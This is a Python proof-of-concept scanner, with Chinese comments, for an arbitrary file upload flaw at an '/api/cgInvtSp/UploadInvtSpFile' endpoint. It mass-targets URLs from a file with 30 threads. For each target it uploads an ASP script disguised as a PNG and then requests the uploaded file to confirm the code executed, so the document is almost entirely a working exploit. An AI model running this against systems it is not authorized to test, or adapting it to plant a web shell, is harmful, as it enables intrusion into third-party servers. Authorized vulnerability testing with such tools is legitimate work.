import re
import textwrap
import requests
import argparse
from multiprocessing.dummy import Pool
import urllib3

urllib3.disable_warnings()


def update(url):
    if 'http' not in url:
        return f'http://{url}'
    else:
        return url


def main(file):
    urls = []
    with open(file, 'r+') as f:
        for i in f.readlines():
            domain = i.strip()
            urls.append(update(domain))
    try:
        pool = Pool(30)
        pool.map(check, urls)
    except Exception as e:
        print(f"线程池异常: {e}")


def check(url):
    domain = update(url)
    domain_l = f'{domain}/api/cgInvtSp/UploadInvtSpFile'

    # 精确构建multipart/form-data请求体（注意换行符）
    boundary = 'e71dfe4c13fec65eb75817f8b56a0150'

    # 构建请求体，注意每个部分后面的\r\n
    body = f'--{boundary}\r\n'
    body += 'Content-Disposition: form-data; name="filedata"; filename="1.asp"\r\n'
    body += 'Content-Type: image/png\r\n'
    body += '\r\n'
    body += '<% response.write("tteesstt")%>\r\n'
    body += f'--{boundary}--\r\n'

    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36 Edg/139.0.0.0',
        'Accept-Encoding': 'gzip, deflate',
        'Accept': '*/*',
        'Connection': 'close',
        'Content-Type': f'multipart/form-data; boundary={boundary}',
        'Content-Length': str(len(body))
    }

    try:
        response = requests.post(domain_l, data=body, headers=headers, verify=False, timeout=10)

        # 调试信息
        print(f"\n=== 检测 {domain} ===")
        print(f"状态码: {response.status_code}")
        print(f"响应内容: {response.text}")

        # 检查响应 - 根据成功响应包的特征
        if response.status_code == 200:
            response_text = response.text

            # 成功特征：errorCode为0且filename为1.asp
            if ('"filename":"1.asp"' in response_text and
                    '"errorCode":0' in response_text and
                    '"filepath":"' in response_text):

                # 提取文件路径
                filepath_pattern = r'"filepath":"([^"]+)"'
                filepath_match = re.search(filepath_pattern, response_text)

                # 提取GUID
                guid_pattern = r'"guid":"([^"]+)"'
                guid_match = re.search(guid_pattern, response_text)

                if filepath_match:
                    filepath = filepath_match.group(1)
                    # 处理文件路径中的反斜杠
                    filepath = filepath.replace('\\\\', '/').replace('\\', '/')
                    print(f"[+] {domain} 存在任意文件上传漏洞！")
                    print(f"    文件路径: {domain}{filepath}")

                    if guid_match:
                        print(f"    GUID: {guid_match.group(1)}")

                    # 验证文件是否真的上传成功
                    verify_url = f"{domain}{filepath}"
                    try:
                        verify_response = requests.get(verify_url, verify=False, timeout=5)
                        if "tteesstt" in verify_response.text:
                            print(f"    [+] 文件访问验证成功: {verify_url}")
                            print(f"    [+] 响应内容: {verify_response.text[:100]}...")
                        else:
                            print(f"    [-] 文件访问验证失败，但上传接口返回成功")
                    except Exception as e:
                        print(f"    [!] 无法验证文件访问: {e}")

                    return True
                else:
                    print(f"[-] {domain} 上传接口返回成功但无法解析文件路径")
                    return False
            else:
                print(f"[-] {domain} 不存在任意文件上传漏洞")
                # 输出详细的错误信息（如果有）
                error_msg_pattern = r'"errorMsg":"([^"]+)"'
                error_msg_match = re.search(error_msg_pattern, response_text)
                if error_msg_match:
                    print(f"    错误信息: {error_msg_match.group(1)}")
                return False
        else:
            print(f"[-] {domain} 请求失败，状态码: {response.status_code}")
            return False

    except requests.exceptions.Timeout:
        print(f"[-] {domain} 请求超时")
        return False
    except requests.exceptions.ConnectionError:
        print(f"[-] {domain} 连接错误")
        return False
    except requests.exceptions.RequestException as e:
        print(f"[-] {domain} 请求异常: {e}")
        return False
    except Exception as e:
        print(f"[-] {domain} 处理异常: {e}")
        return False


if __name__ == '__main__':
    banner = '''
    _______________.___.    ____.
    \______   \__  |   |   |    |
     |       _//   |   |   |    |
     |    |   \\____   /\__|    |
     |____|_  // ______\________|
            \/ \/                
        '''
    print(banner)
    parser = argparse.ArgumentParser(
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent('''
        使用说明:
        -u URL   检测单个URL
        -f FILE  从文件批量检测URL
        示例: 
          python script.py -u http://example.com
          python script.py -f targets.txt
        ''')
    )
    parser.add_argument("-u", dest="url", type=str, help="要检测的URL")
    parser.add_argument("-f", dest="file", type=str, help="包含URL的文件")
    args = parser.parse_args()

    if args.url:
        check(args.url)
    elif args.file:
        main(args.file)
    else:
        parser.print_help()